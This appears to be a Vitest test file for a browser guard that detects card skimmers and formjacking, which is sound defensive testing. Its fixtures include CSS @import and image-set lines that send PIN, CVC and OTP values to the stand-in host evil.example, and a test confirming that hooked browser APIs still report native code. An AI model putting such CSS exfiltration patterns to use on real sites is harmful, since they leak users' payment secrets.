import { describe, expect, it } from 'vitest';
import { existsSync, readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import vm from 'node:vm';
import { extractSubresourceUrlsFromHtml, extractUrlsFromCssValue } from '../src/detection/skimmer';

describe('v1.8.7 Wave-7 DOMParser, Formjacking, CSS @import/image-set, Pre-Connected WebTransport & Print-Loop Guard', () => {
  it('extracts string-literal CSS @import "..." and image-set("...") URLs without url()', () => {
    const css = `
      @import "https://evil.example/steal1.css?pin=886499";
      @import 'https://evil.example/steal2.css?cvc=842';
      .hero { background-image: image-set("https://evil.example/iset.avif?otp=739204" 1x); }
    `;
    const extracted = extractUrlsFromCssValue(css);
    expect(extracted).toContain('https://evil.example/steal1.css?pin=886499');
    expect(extracted).toContain('https://evil.example/steal2.css?cvc=842');
    expect(extracted).toContain('https://evil.example/iset.avif?otp=739204');

    const html = `<style>@import "https://evil.example/html-imp.css?pin=886499";</style>`;
    expect(extractSubresourceUrlsFromHtml(html)).toContain('https://evil.example/html-imp.css?pin=886499');
  });

  it('cloaks DOMParser.parseFromString, WebTransport stream methods, and window.print while blocking print-freeze loops', () => {
    const builtGuardPath = resolve(process.cwd(), 'dist/page-guard.js');
    if (!existsSync(builtGuardPath)) return;
    const code = readFileSync(builtGuardPath, 'utf8');

    class StubBase {
      tagName = 'DIV';
      addEventListener() {}
      setAttribute() {}
      setAttributeNS() {}
      appendChild<T>(n: T): T {
        return n;
      }
      insertBefore<T>(n: T): T {
        return n;
      }
    }

    class MockDOMParser {
      parseFromString(s: string, type: string) {
        return { parsed: s, type };
      }
    }

    class MockWebTransport {
      url: string;
      closed = false;
      constructor(url: string) {
        this.url = url;
      }
      createUnidirectionalStream() {
        return Promise.resolve('uni-ok');
      }
      createBidirectionalStream() {
        return Promise.resolve('bidi-ok');
      }
      close() {
        this.closed = true;
      }
    }

    let printCalls = 0;
    const fakeDoc = {
      documentElement: { getAttribute: () => 's|c|n|zh_TW', removeAttribute: () => {} },
      body: { textContent: '', children: [] },
      implementation: {
        createHTMLDocument: () => ({ parsed: '', type: 'text/html', inertEmpty: true }),
        createDocument: () => ({ parsed: '', type: 'xml', inertEmpty: true })
      },
      baseURI: 'https://app.example/account',
      hidden: false,
      visibilityState: 'visible',
      addEventListener: () => {}
    };

    const sandbox: Record<string, unknown> = {
      URL,
      DOMException: globalThis.DOMException,
      EventTarget: StubBase,
      Node: StubBase,
      Element: StubBase,
      HTMLElement: StubBase,
      HTMLInputElement: StubBase,
      HTMLFormElement: class extends StubBase {
        submit() {}
        requestSubmit() {}
      },
      HTMLAnchorElement: class extends StubBase {
        click() {}
      },
      HTMLCanvasElement: class extends StubBase {
        toDataURL() {
          return '';
        }
      },
      HTMLIFrameElement: StubBase,
      HTMLDocument: StubBase,
      Document: class extends StubBase {
        write() {}
        writeln() {}
      },
      DOMParser: MockDOMParser,
      WebTransport: MockWebTransport,
      CustomEvent: class CustomEvent {
        type: string;
        detail: unknown;
        constructor(type: string, init?: { detail?: unknown }) {
          this.type = type;
          this.detail = init?.detail;
        }
      },
      location: { href: 'https://app.example/account', hostname: 'app.example', port: '', protocol: 'https:' },
      history: { pushState() {}, replaceState() {} },
      navigator: { language: 'zh-TW', clipboard: { writeText: async () => {}, readText: async () => '' } },
      document: fakeDoc,
      fetch: async () => ({ ok: true }),
      open: () => null,
      print: () => {
        printCalls++;
      },
      dispatchEvent: () => true,
      addEventListener: () => {},
      XMLHttpRequest: class {
        open() {}
        setRequestHeader() {}
        send() {}
        abort() {}
      },
      setTimeout,
      clearTimeout
    };
    sandbox.window = sandbox;
    sandbox.globalThis = sandbox;

    const ctx = vm.createContext(sandbox);
    vm.runInContext(code, ctx);

    const toStr = (expr: string) => String(vm.runInContext(`Function.prototype.toString.call(${expr})`, ctx));
    expect(toStr('DOMParser.prototype.parseFromString')).toContain('[native code]');
    expect(toStr('WebTransport.prototype.createUnidirectionalStream')).toContain('[native code]');
    expect(toStr('WebTransport.prototype.createBidirectionalStream')).toContain('[native code]');
    expect(toStr('window.print')).toContain('[native code]');

    // Single legitimate print() succeeds; rapid 2nd & 3rd print() calls within 4s are blocked!
    const winPrint = sandbox.print as () => void;
    winPrint();
    winPrint();
    winPrint();
    expect(printCalls).toBe(1);
  });
});
